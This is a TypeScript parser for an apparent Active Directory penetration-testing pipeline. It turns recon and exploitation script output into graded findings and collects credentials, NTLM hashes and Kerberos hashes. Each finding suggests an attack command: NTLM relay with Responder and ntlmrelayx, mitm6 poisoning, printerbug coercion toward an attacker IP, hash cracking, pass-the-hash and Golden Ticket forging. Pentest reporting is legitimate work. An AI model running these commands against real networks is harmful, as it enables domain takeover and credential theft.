/**
 * parse-output.ts
 * ───────────────
 * Parses the EXACT output format of:
 *   recon.py v6.10           → phase=RECON
 *   phase2a_exploitation.py  → phase=PHASE2A
 *   phase2b_post_exploit.py  → phase=PHASE2B
 *
 * Script tagging system:
 *   [CRITICAL] █████  message
 *   [HIGH    ] ████   message
 *   [MEDIUM  ] ███    message
 *   [FOUND]  message
 *   [+]  info
 */

import { stripAnsi } from '@/lib/utils';
import type { CriticalFinding } from '@/lib/types';

export interface ParsedFinding extends CriticalFinding {
  source: 'parser';
  category: 'CREDENTIALS' | 'AD-ENUM' | 'EXPLOITS' | 'NETWORK' | 'SYSTEM' | 'OTHER';
}

export interface ParsedHost {
  ip: string;
  name?: string;
  role?: string;
  os?: string;
  ports: string[];
  domain?: string;
}

// ─── Helpers ──────────────────────────────────────────────────────────────────

function uniq<T>(arr: T[]): T[] { return [...new Set(arr)]; }

function makeF(
  title: string,
  severity: CriticalFinding['severity'],
  description: string,
  evidence: string,
  recommendation: string,
): ParsedFinding {
  return { title, severity, description, evidence, recommendation, source: 'parser', category: 'OTHER' };
}

// ─── Native script severity-tag extractor ─────────────────────────────────────
// Catches: [CRITICAL] █████ message   [HIGH    ] ████ message   etc.

function extractNativeFindings(output: string): ParsedFinding[] {
  const findings: ParsedFinding[] = [];
  const seen = new Set<string>();
  const re = /\[(CRITICAL|HIGH\s*|MEDIUM\s*|LOW\s*|INFO\s*)\]\s*█*\s*(.+)/g;

  for (const m of output.matchAll(re)) {
    const rawSev = m[1].trim().toUpperCase();
    const msg    = m[2].trim();
    const key    = msg.slice(0, 60).toLowerCase();
    if (seen.has(key)) continue;
    seen.add(key);

    const sev: CriticalFinding['severity'] =
      rawSev === 'CRITICAL' ? 'CRITICAL'
      : rawSev === 'HIGH'   ? 'HIGH'
      : rawSev === 'MEDIUM' ? 'MEDIUM'
      : rawSev === 'LOW'    ? 'LOW' : 'INFO';

    // Grab the 3 lines after for evidence, filtering out "decorations"
    const lineStart = output.indexOf(m[0]);
    const rawLines = output.slice(lineStart + m[0].length, lineStart + m[0].length + 1000)
      .split('\n')
      .slice(1, 20); // Look ahead up to 20 lines

    const evidenceLines: string[] = [];
    for (const l of rawLines) {
      const trimmed = l.trim();
      if (!trimmed || trimmed.length < 3) continue;
      
      // Stop conditions: new finding, new step, or boxed header
      if (/^\[(CRITICAL|HIGH|MEDIUM|LOW|INFO)\s*\]/i.test(trimmed)) break;
      if (/STEP|CHAIN|PHASE|Available|Recommended|Output Files|Loot from|Web —|Linux —|Host Population/i.test(trimmed)) break;
      if (trimmed.includes('%%%%') || trimmed.includes('════')) break;
      if (trimmed.startsWith('╔') || trimmed.startsWith('╚') || trimmed.startsWith('║')) break;
      if (trimmed.startsWith('[+]') || trimmed.startsWith('$')) break;
      
      // Filter out purely decorative lines but don't stop
      if ((trimmed.match(/[%█═║╔╝╚╗─━┃┏┓┗┛┣┫┳┻╋=]/g) || []).length > 3) continue;
      
      evidenceLines.push(trimmed);
      if (evidenceLines.length >= 8) break; // Limit to 8 clean lines
    }

    const evidence = evidenceLines.join('\n');
    
    // If evidence is empty or just contains script markers, it's likely a false positive header
    // We still include it but the Deduplication Engine will later prefer the detailed version
    findings.push(makeF(msg.replace(/→.*$/, '').trim(), sev, msg, evidence, ''));
  }
  return findings;
}

// ─── Live hosts ───────────────────────────────────────────────────────────────

function extractLiveHosts(output: string): ParsedFinding[] {
  const countM = output.match(/Found\s+(\d+)\s+live hosts?/i);
  if (!countM) return [];
  const count = parseInt(countM[1]);

  const ips: string[] = [];
  const section = output.slice(output.indexOf(countM[0]));
  for (const m of section.matchAll(/→\s+(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/g)) {
    ips.push(m[1]);
    if (ips.length >= count + 5) break;
  }

  if (ips.length === 0) return [];
  return [makeF(
    `${ips.length} Live Host(s) Discovered`,
    ips.length > 5 ? 'HIGH' : 'MEDIUM',
    `${ips.length} host(s) found on target subnet via port scan.`,
    `Hosts:\n${ips.join('\n')}`,
    `nmap -sV -sC -p- <IP>  (enumerate each host)`,
  )];
}

// ─── Host roles / fingerprinting ──────────────────────────────────────────────

function extractHostRoles(output: string): ParsedFinding[] {
  const findings: ParsedFinding[] = [];
  // Script prints:
  //   Fingerprinting: 10.211.11.10
  //     [GC/DC]  DC     Windows Server 2019 Datacenter 17763 x64
  //     Domain: tryhackme.loc  |  Ports: 16
  const re = /Fingerprinting:\s+(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\s*\n\s+\[([^\]]+)\]\s+(\S+)\s+(.*)/g;
  for (const m of output.matchAll(re)) {
    const [, ip, role, name, os] = m;
    findings.push(makeF(
      `Host: ${name.trim()} (${ip}) — ${role.trim()}`,
      role.includes('DC') || role.includes('GC') ? 'HIGH' : 'MEDIUM',
      `${name.trim()} at ${ip} is a ${role.trim()}. OS: ${os.trim()}`,
      `IP: ${ip}\nRole: ${role.trim()}\nOS: ${os.trim()}`,
      role.includes('DC')
        ? `ldapsearch -x -H ldap://${ip} -b "DC=domain,DC=local"\nnxc smb ${ip} --pass-pol`
        : `nmap -sV -sC ${ip}\nnxc smb ${ip} -u '' -p '' --shares`,
    ));
  }
  return findings;
}

// ─── Domain detection ─────────────────────────────────────────────────────────

function extractDomainInfo(output: string): ParsedFinding[] {
  const domM = output.match(/(?:Elected domain|Long domain name is):\s+([\w.-]+\.(?:local|loc|com|corp|lan|net|org))/i);
  if (!domM) return [];
  const domain = domM[1];
  const dcM    = output.match(/(?:Verified KDC IP for [\w.]+:|FOUND.*KDC IP[^:]*:)\s*(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/i)
    ?? output.match(/DC\s*:\s*(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/);
  const dcIp = dcM?.[1] ?? '';

  return [makeF(
    `AD Domain Identified: ${domain}`,
    'MEDIUM',
    `Target Active Directory domain: ${domain}${dcIp ? `. DC: ${dcIp}` : ''}.`,
    `Domain: ${domain}${dcIp ? `\nDC IP: ${dcIp}` : ''}`,
    `enum4linux-ng -A ${dcIp || '<DC_IP>'}\nbloodhound-python -d ${domain} -u USER -p PASS -dc ${dcIp || '<DC_IP>'} -c All`,
  )];
}

// ─── Password policy ──────────────────────────────────────────────────────────

function extractPasswordPolicy(output: string): ParsedFinding[] {
  if (!/Lockout.*Threshold|LOCKOUT POLICY/i.test(output)) return [];
  const threshold = output.match(/(?:Account\s+)?Lockout\s+Threshold\s*:\s*(\d+)/i)?.[1] ?? '?';
  const window    = output.match(/Reset Account Lockout Counter\s*:\s*([^\n]+)/i)?.[1]?.trim() ?? '?';
  const duration  = output.match(/Locked\s+Account\s+Duration\s*:\s*([^\n]+)/i)?.[1]?.trim() ?? '?';
  const minLen    = output.match(/Minimum\s+password\s+length\s*:\s*(\d+)/i)?.[1] ?? '?';
  const safeSpray = output.match(/SAFE SPRAY\s*:\s*MAX\s*(\d+)/i)?.[1] ?? String(Math.max(1, parseInt(threshold || '10') - 2));

  return [makeF(
    threshold === '0'
      ? 'No Lockout Policy — Brute Force Safe'
      : `Password Policy: Lockout at ${threshold} attempts (${window} window)`,
    threshold === '0' ? 'CRITICAL' : parseInt(minLen || '99') < 8 ? 'MEDIUM' : 'LOW',
    `Min length: ${minLen} | Lockout threshold: ${threshold} | Obs window: ${window} | Duration: ${duration} | Safe spray: max ${safeSpray} attempts per user`,
    `Min length: ${minLen}\nLockout threshold: ${threshold}\nObs window: ${window}\nDuration: ${duration}`,
    `Safe spray:\nnxc smb <DC_IP> -u users.txt -p 'Password1' --no-bruteforce --continue-on-success\n(max ${safeSpray} attempts per user per ${window})`,
  )];
}

// ─── User enumeration ─────────────────────────────────────────────────────────

function extractUsers(output: string): ParsedFinding[] {
  const users = new Set<string>();
  
  // Pattern 1: lookupsid.py results
  for (const m of output.matchAll(/\d+: [\w-]+\\([\w.-]+) \(SidTypeUser\)/g)) {
    if (!m[1].endsWith('$')) users.add(m[1]);
  }
  
  // Pattern 2: SUMMARY list at the end
  const listMatch = output.match(/Valid Users Found \(\d+\):([\s\S]+?)(?:\n\n|\n\s*\n|NEXT STEPS)/i);
  if (listMatch) {
    for (const m of listMatch[1].matchAll(/→\s+([\w.-]+)/g)) {
      users.add(m[1]);
    }
  }

  if (users.size === 0) return [];
  return [makeF(
    `${users.size} Domain Users Enumerated`,
    'HIGH',
    `${users.size} accounts enumerated without credentials. Enables targeted spray and AS-REP roasting.`,
    `Users (${users.size}):\n${Array.from(users).join('\n')}`,
    'GetNPUsers.py DOMAIN/ -dc-ip <DC_IP> -no-pass -request -usersfile users.txt'
  )];
}

// ─── SMB shares ───────────────────────────────────────────────────────────────

function extractShares(output: string): ParsedFinding[] {
  const findings: ParsedFinding[] = [];

  // "Anonymous READ access on N non-default share(s): share1, share2"
  const anonM = output.match(/Anonymous READ access on\s+(\d+)\s+non-default share\(s\):\s*([^\n]+)/i);
  if (anonM) {
    findings.push(makeF(
      `Anonymous SMB Read on ${anonM[1]} Share(s): ${anonM[2].trim()}`,
      'HIGH',
      `Unauthenticated read access on: ${anonM[2].trim()}. May contain credentials or sensitive data.`,
      `Shares: ${anonM[2].trim()}`,
      `smbclient //<DC_IP>/<SHARE> -N\nsmbget -R smb://<DC_IP>/<SHARE>/ -a`,
    ));
  }

  // "N HIGH-VALUE file(s) found"
  const hvM = output.match(/(\d+)\s+HIGH-VALUE file\(s\) found/i);
  if (hvM) {
    const files = [...output.matchAll(/→\s+(\\\\[^\n]+)/g)].map(m => m[1]);
    findings.push(makeF(
      `${hvM[1]} High-Value File(s) in Accessible Shares`,
      'CRITICAL',
      `${hvM[1]} high-value file(s) found in anonymous SMB shares. May contain flags, credentials, configs.`,
      `Files:\n${files.slice(0, 10).join('\n')}`,
      `smbget -R smb://<DC_IP>/<SHARE>/ -a\ncat <file>`,
    ));
  }

  // SMB signing disabled (from fingerprinting line "⚠ SIGNING OFF")
  const signingOff: string[] = [];
  for (const m of output.matchAll(/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})[^\n]*(?:SMB Signing DISABLED|SIGNING OFF)/gi)) {
    signingOff.push(m[1]);
  }
  // Also from WRK line: "[WORKSTATION]  WRK ... ⚠ SIGNING OFF"
  for (const m of output.matchAll(/\[WORKSTATION\][^\n]*\n.*?(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})[^\n]*SIGNING OFF/gi)) {
    if (!signingOff.includes(m[1])) signingOff.push(m[1]);
  }
  // From the relay targets section
  const relaySection = output.match(/SMB Relay Targets[\s\S]{0,600}/);
  if (relaySection) {
    for (const m of relaySection[0].matchAll(/→\s+(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/g)) {
      if (!signingOff.includes(m[1])) signingOff.push(m[1]);
    }
  }

  if (signingOff.length > 0) {
    findings.push(makeF(
      `SMB Signing Disabled — NTLM Relay Targets: ${signingOff.join(', ')}`,
      'HIGH',
      `SMB signing disabled on ${signingOff.join(', ')}. Captured NTLM auth can be relayed to these hosts for code execution without cracking passwords.`,
      `Relay targets: ${signingOff.join(', ')}`,
      `sudo responder -I tun0 -rdwv --disable-ess\nsudo impacket-ntlmrelayx -tf relay_targets.txt -smb2support`,
    ));
  }

  // SMBv1
  const smb1: string[] = [...output.matchAll(/SMB\s+(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})[^\n]*SMBv1:True/gi)].map(m => m[1]);
  if (smb1.length > 0 || /SMBv1.*true|SMB\s+1\.0:\s+true/i.test(output)) {
    findings.push(makeF(
      `SMBv1 Enabled${smb1.length > 0 ? ` on ${smb1.join(', ')}` : ''}`,
      'MEDIUM',
      `SMBv1 is enabled — legacy protocol with critical vulnerabilities (EternalBlue MS17-010).`,
      `SMBv1 hosts: ${smb1.join(', ') || 'detected in output'}`,
      `nmap --script smb-vuln-ms17-010 -p 445 ${smb1.join(' ') || '<HOSTS>'}`,
    ));
  }

  return findings;
}

// ─── Kerberos ─────────────────────────────────────────────────────────────────

function extractASREP(output: string): ParsedFinding[] {
  const hashes = [...output.matchAll(/(\$krb5asrep\$\d+\$[^\s"']+)/g)].map(m => m[1]);
  if (hashes.length === 0) return [];
  return [makeF(
    `AS-REP Hash(es) Captured — ${hashes.length} Account(s) (Pre-Auth Disabled)`,
    'CRITICAL',
    `${hashes.length} AS-REP hash(es) captured. Crack offline to obtain plaintext passwords.`,
    `Hashes:\n${hashes.slice(0, 5).join('\n')}`,
    `hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt --force\njohn --wordlist=/usr/share/wordlists/rockyou.txt asrep_hashes.txt`,
  )];
}

function extractKerberoasting(output: string): ParsedFinding[] {
  const hashes = [...output.matchAll(/(\$krb5tgs\$\d+\$[^\s"']+)/g)].map(m => m[1]);
  if (hashes.length === 0) return [];
  return [makeF(
    `Kerberoast TGS Hash(es) — ${hashes.length} Service Account(s)`,
    'HIGH',
    `${hashes.length} TGS ticket hash(es) captured for offline cracking.`,
    `Hashes:\n${hashes.slice(0, 5).join('\n')}`,
    `hashcat -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt --force`,
  )];
}

// ─── NTLM hashes ──────────────────────────────────────────────────────────────

function extractNTLMHashes(output: string): ParsedFinding[] {
  const seen = new Set<string>();
  const hashes: string[] = [];
  for (const m of output.matchAll(/([^:\s\\]+(?:\\[^:\s]+)?):\d+:[a-fA-F0-9]{32}:[a-fA-F0-9]{32}:::/g)) {
    if (!seen.has(m[0])) { seen.add(m[0]); hashes.push(m[0]); }
  }
  if (hashes.length === 0) return [];

  const hasKrbtgt = hashes.some(h => /krbtgt/i.test(h));
  const hasAdmin  = hashes.some(h => /\badministrator\b|\badmin\b/i.test(h));
  return [makeF(
    `${hashes.length} NTLM Hash(es) Dumped${hasKrbtgt ? ' — krbtgt (Golden Ticket)' : hasAdmin ? ' — Admin' : ''}`,
    hasKrbtgt || hasAdmin ? 'CRITICAL' : 'HIGH',
    `${hashes.length} NTLM hash(es) extracted. ${hasKrbtgt ? 'krbtgt captured — Golden Ticket possible.' : hasAdmin ? 'Domain Admin hash captured.' : 'Use for Pass-the-Hash or offline cracking.'}`,
    `Hashes:\n${hashes.slice(0, 10).join('\n')}${hashes.length > 10 ? `\n...+${hashes.length - 10} more` : ''}`,
    hasKrbtgt
      ? `Golden Ticket:\nimpacket-ticketer -nthash <krbtgt_NT> -domain-sid <SID> -domain <DOMAIN> administrator`
      : `PTH: impacket-psexec -hashes <LM>:<NT> DOMAIN/admin@<IP>\nCrack: hashcat -m 1000 hashes.txt rockyou.txt`,
  )];
}

// ─── Plaintext creds / Pwn3d ──────────────────────────────────────────────────

function extractPlaintextCreds(output: string): ParsedFinding[] {
  const creds: string[] = [];
  for (const m of output.matchAll(/\[\+\]\s+[\w.-]+\\([\w.-]+):(\S+)\s+\(Pwn3d!\)/g)) creds.push(`${m[1]}:${m[2]}`);
  for (const m of output.matchAll(/(?:cleartext|plaintext)[:\s]+([^\s:]+):(\S+)/gi)) creds.push(`${m[1]}:${m[2]}`);
  if (creds.length === 0) return [];
  return [makeF(
    `${creds.length} Plaintext Credential(s) Captured`,
    'CRITICAL',
    `${creds.length} plaintext credential(s) obtained — direct auth without cracking.`,
    `Credentials:\n${uniq(creds).slice(0, 10).join('\n')}`,
    `nxc smb <RANGE> -u <user> -p <pass> --continue-on-success`,
  )];
}

function extractPwned(output: string): ParsedFinding[] {
  const ips = uniq([...output.matchAll(/SMB\s+(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\s+\d+\s+\S+\s+\[\+\][^\n]+\(Pwn3d!\)/g)].map(m => m[1]));
  if (ips.length === 0) return [];
  return [makeF(
    `Admin Confirmed on ${ips.length} Host(s) — (Pwn3d!)`,
    'CRITICAL',
    `Local admin access confirmed on ${ips.join(', ')} via SMB.`,
    `Admin hosts: ${ips.join(', ')}`,
    `impacket-psexec DOMAIN/user:pass@<IP>\nimpacket-secretsdump DOMAIN/user:pass@<IP>`,
  )];
}

// ─── LDAP ─────────────────────────────────────────────────────────────────────

function extractLDAPFindings(output: string): ParsedFinding[] {
  const findings: ParsedFinding[] = [];

  if (/LDAP signing NOT required/i.test(output)) {
    const ip = output.match(/LDAP signing NOT required on (\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/i)?.[1] ?? '<DC>';
    findings.push(makeF(
      `LDAP Signing NOT Required on ${ip} — Relay to LDAP/RBCD`,
      'CRITICAL',
      `LDAP signing not enforced on ${ip}. Relay NTLM auth to LDAP to create machine accounts (RBCD), modify ACLs, or DCSync.`,
      `DC: ${ip}\nFull chain: responder → relay → addcomputer → rbcd → getTGT → psexec`,
      `sudo impacket-ntlmrelayx --delegate-access -t ldap://${ip} -smb2support`,
    ));
  }

  if (/Channel binding.*NOT enforced|LDAPS relay viable/i.test(output)) {
    findings.push(makeF(
      'LDAP Channel Binding NOT Enforced — LDAPS Relay Also Viable',
      'CRITICAL',
      'Both LDAP and LDAPS relay are possible — multiple relay paths to domain compromise.',
      'Channel binding not required detected',
      `sudo impacket-ntlmrelayx --delegate-access -t ldaps://<DC_IP> -smb2support`,
    ));
  }

  if (/Anonymous.*LDAP.*bind|LDAP.*anonymous.*bind/i.test(output)) {
    findings.push(makeF(
      'LDAP Anonymous Bind — Unauthenticated AD Object Enumeration',
      'HIGH',
      'Anonymous LDAP bind enabled — all AD users, groups, computers, GPOs readable without credentials.',
      'Anonymous bind detected',
      `ldapsearch -x -H ldap://<DC_IP> -b "DC=domain,DC=local"\nldapsearch -x -H ldap://<DC_IP> -b "" -s base "(objectClass=*)"`,
    ));
  }

  return findings;
}

// ─── Other findings ───────────────────────────────────────────────────────────

function extractIPv6(output: string): ParsedFinding[] {
  if (!/IPv6.*active|mitm6/i.test(output)) return [];
  const v6 = [...output.matchAll(/→\s+(fe80::[^\s]+)/g)].map(m => m[1]);
  return [makeF(
    'IPv6 Active — mitm6 DHCPv6 Poisoning Possible',
    'HIGH',
    `IPv6 active${v6.length ? ` (${v6.join(', ')})` : ''}. mitm6 can poison DHCPv6 to capture NTLM auth and relay to LDAP.`,
    `IPv6 hosts: ${v6.join(', ') || 'detected'}`,
    `sudo mitm6 -d <DOMAIN> -i tun0\nsudo impacket-ntlmrelayx -6 -t ldaps://<DC_IP> --delegate-access -smb2support`,
  )];
}

function extractRPCFindings(output: string): ParsedFinding[] {
  const findings: ParsedFinding[] = [];

  if (/MS-RPRN.*Print Spooler.*PrintBug/i.test(output)) {
    const ips = uniq([...output.matchAll(/RPC: MS-RPRN.*?on (\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/gi)].map(m => m[1]));
    findings.push(makeF(
      `Print Spooler (PrintBug) Active — Coercion Possible on ${ips.join(', ') || 'DC'}`,
      'HIGH',
      `MS-RPRN (Print Spooler) exposed. PrinterBug coerces DC to authenticate to attacker for relay/capture.`,
      `Hosts: ${ips.join(', ')}`,
      `python3 printerbug.py DOMAIN/USER:PASS@<DC> <ATTACKER_IP>`,
    ));
  }

  return findings;
}

function extractADCS(output: string): ParsedFinding[] {
  if (!/ADCS|certipy|ESC[1-8]/i.test(output)) return [];
  const escs = uniq([...output.matchAll(/ESC[1-8]/g)].map(m => m[0]));
  return [makeF(
    `ADCS${escs.length > 0 ? ` — Vulnerable Templates: ${escs.join(', ')}` : ' Detected — Audit Required'}`,
    escs.length > 0 ? 'CRITICAL' : 'HIGH',
    `ADCS detected${escs.length > 0 ? `. Vulnerable: ${escs.join(', ')}` : '. Run certipy with credentials.'}`,
    escs.length > 0 ? `ESC vulns: ${escs.join(', ')}` : 'ADCS CA present',
    `certipy find -u USER@DOMAIN -p PASS -dc-ip <DC_IP> -stdout`,
  )];
}

function extractDomainSID(output: string): ParsedFinding[] {
  const m = output.match(/Domain SID is: (S-1-5-21-[\d-]+)/i);
  if (!m) return [];
  return [makeF(
    `Domain SID: ${m[1]}`,
    'INFO',
    `Domain SID enumerated via RPC/Null session. Required for Golden Ticket and SID history attacks.`,
    `SID: ${m[1]}`,
    `impacket-ticketer -nthash <krbtgt_NT> -domain-sid ${m[1]} -domain <DOMAIN> administrator`
  )];
}

function extractZeroLogon(output: string): ParsedFinding[] {
  if (!/ZeroLogon/i.test(output)) return [];
  const vuln  = /VULNERABLE|EXPLOITABLE/i.test(output);
  const incon = /INCONCLUSIVE|timeout/i.test(output);
  if (!vuln && !incon) return [];
  return [makeF(
    `ZeroLogon CVE-2020-1472 — ${vuln ? 'VULNERABLE' : 'Inconclusive'}`,
    vuln ? 'CRITICAL' : 'MEDIUM',
    vuln ? 'ZeroLogon confirmed — full DC takeover without credentials.' : 'ZeroLogon check timed out — re-run manually.',
    output.match(/ZeroLogon[^\n]+/)?.[0] ?? '',
    `python3 zerologon_tester.py <DC_NAME> <DC_IP>`,
  )];
}

function extractSuccessfulAuth(output: string): ParsedFinding[] {
  const successes = uniq([...output.matchAll(/\[\+\]\s+([\w.]+\\[\w.]+:\S+)/g)].map(m => m[1]));
  if (successes.length === 0) return [];
  const pwned = successes.filter(s => output.includes(`${s} (Pwn3d!)`));
  return [makeF(
    `${successes.length} Valid Credential(s) Confirmed${pwned.length > 0 ? ` — ${pwned.length} Admin` : ''}`,
    pwned.length > 0 ? 'CRITICAL' : 'HIGH',
    `${successes.length} credential(s) valid.${pwned.length > 0 ? ` ${pwned.length} with local admin.` : ''}`,
    successes.slice(0, 10).join('\n'),
    `impacket-psexec <cred>@<IP>\nnxc smb <RANGE> -u <user> -p <pass> --continue-on-success`,
  )];
}

function extractDCSync(output: string): ParsedFinding[] {
  if (!/dcsync|ntds\.dit|drsuapi/i.test(output)) return [];
  return [makeF(
    'DCSync / NTDS.dit Dump — Full Domain Compromise',
    'CRITICAL',
    'All domain account hashes obtained via DCSync or NTDS.dit extraction.',
    output.match(/(?:dcsync|ntds|secretsdump)[^\n]*/i)?.[0] ?? '',
    `1. Reset ALL passwords\n2. Reset krbtgt TWICE\n3. Enable Protected Users`,
  )];
}

// ─── Host parser (for the Discovered Hosts table in UI) ───────────────────────

export function parseHosts(rawOutput: string): ParsedHost[] {
  const output = stripAnsi(rawOutput);
  const hosts: Map<string, ParsedHost> = new Map();

  // Fingerprinting blocks
  const fpRe = /Fingerprinting:\s+(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\s*\n([\s\S]{0,400}?)(?=\n\s*(?:Fingerprinting:|╔|STEP|\[FOUND\]|DC not found))/g;
  for (const m of output.matchAll(fpRe)) {
    const ip    = m[1];
    const block = m[2];
    const roleM = block.match(/\[([^\]]+)\]\s+(\S+)\s+(.*)/);
    const domM  = block.match(/Domain:\s+([\w.-]+)/);
    const portsM = block.match(/Ports:\s+([\d,]+)/);
    hosts.set(ip, {
      ip,
      name:   roleM?.[2]?.trim(),
      role:   roleM?.[1]?.trim(),
      os:     roleM?.[3]?.split('|')[0]?.trim(),
      domain: domM?.[1],
      ports:  portsM?.[1]?.split(',').filter(Boolean) ?? [],
    });
  }

  // Port scan blocks: "[1/3] Scanning 10.x.x.x..."
  const scanRe = /\[\d+\/\d+\]\s+Scanning\s+(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\.\.\.([\s\S]{0,600}?)(?=\n\s*\[\d|╔|$)/g;
  for (const m of output.matchAll(scanRe)) {
    const ip    = m[1];
    const ports = [...m[2].matchAll(/→\s+(\d+)\s+\S+/g)].map(p => p[1]);
    if (!hosts.has(ip)) hosts.set(ip, { ip, ports });
    else hosts.get(ip)!.ports = uniq([...hosts.get(ip)!.ports, ...ports]);
  }

  // Fallback: live hosts list
  if (hosts.size === 0) {
    const cm = output.match(/Found\s+\d+\s+live hosts?/i);
    if (cm) {
      const sec = output.slice(output.indexOf(cm[0]));
      for (const m of sec.matchAll(/→\s+(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/g)) {
        hosts.set(m[1], { ip: m[1], ports: [] });
      }
    }
  }

  return Array.from(hosts.values());
}

// ─── Main export ──────────────────────────────────────────────────────────────

export function parseRawOutput(rawOutput: string, phase: string): ParsedFinding[] {
  const output = stripAnsi(rawOutput);

  const all: ParsedFinding[] = [
    ...extractNativeFindings(output),   // script's own [CRITICAL]/[HIGH]/etc tags
    ...extractLiveHosts(output),
    ...extractHostRoles(output),
    ...extractDomainInfo(output),
    ...extractPasswordPolicy(output),
    ...extractUsers(output),
    ...extractShares(output),
    ...extractASREP(output),
    ...extractKerberoasting(output),
    ...extractNTLMHashes(output),
    ...extractPlaintextCreds(output),
    ...extractPwned(output),
    ...extractLDAPFindings(output),
    ...extractIPv6(output),
    ...extractRPCFindings(output),
    ...extractADCS(output),
    ...extractDomainSID(output),
    ...extractZeroLogon(output),
    ...extractSuccessfulAuth(output),
    ...extractDCSync(output),
  ];

  // --- Smart Deduplication Engine ---
  const unique: Record<string, ParsedFinding> = {};
  
  all.forEach(f => {
    // 1. Strip symbols, ANSI, and spaces for a "Pure" title
    const pure = f.title.toLowerCase()
      .replace(/[\u001b\u009b][[()#;?]*(?:[0-9]{1,4}(?:;[0-9]{0,4})*)?[0-9A-ORZcf-nqry=><]/g, '') // ANSI
      .replace(/[^a-z0-9]/g, ''); // Alpha-numeric only
    
    // 2. Assign to a technical Merge Group
    let key = pure.slice(0, 50);
    if (pure.includes('ldapsigning') || pure.includes('ldapchannel') || pure.includes('relaytoldap')) {
      key = 'GROUP_LDAP_RELAY';
    } else if (pure.includes('asrep') || pure.includes('kerberos')) {
      key = 'GROUP_KERBEROS';
    } else if (pure.includes('userenumerated')) {
      const count = f.title.match(/\d+/)?.[0] || 'num';
      key = `GROUP_USERS_${count}`;
    }

    const existing = unique[key];
    const sMap: Record<string, number> = { CRITICAL: 0, HIGH: 1, MEDIUM: 2, LOW: 3, INFO: 4 };

    if (!existing) {
      unique[key] = f;
    } else {
      const currentScore = (f.evidence?.length || 0) + (f.evidence && !f.evidence.includes('%%%%') ? 500 : 0);
      const existingScore = (existing.evidence?.length || 0) + (existing.evidence && !existing.evidence.includes('%%%%') ? 500 : 0);

      // Keep the most "important" one
      if (sMap[f.severity] < sMap[existing.severity]) {
        unique[key] = f;
      } else if (sMap[f.severity] === sMap[existing.severity] && currentScore > existingScore) {
        unique[key] = f;
      }
    }
  });

  const deduped = Object.values(unique).map(f => {
    let category: ParsedFinding['category'] = 'OTHER';
    const t = f.title.toLowerCase();
    
    if (t.includes('hash') || t.includes('password') || t.includes('cred') || t.includes('as-rep') || t.includes('tgs')) category = 'CREDENTIALS';
    else if (t.includes('user') || t.includes('domain') || t.includes('group') || t.includes('anonymous') || t.includes('enum') || t.includes('bind')) category = 'AD-ENUM';
    else if (t.includes('relay') || t.includes('exploit') || t.includes('pwn') || t.includes('roast') || t.includes('signing')) category = 'EXPLOITS';
    else if (t.includes('host') || t.includes('port') || t.includes('network') || t.includes('scan') || t.includes('iis')) category = 'NETWORK';
    else if (t.includes('rpc') || t.includes('os') || t.includes('smb') || t.includes('spooler') || t.includes('adcs') || t.includes('sid')) category = 'SYSTEM';
    
    return { ...f, category };
  });

  // Sort CRITICAL → INFO
  const order: Record<string, number> = { CRITICAL: 0, HIGH: 1, MEDIUM: 2, LOW: 3, INFO: 4 };
  return deduped.sort((a, b) => (order[a.severity] ?? 9) - (order[b.severity] ?? 9));
}
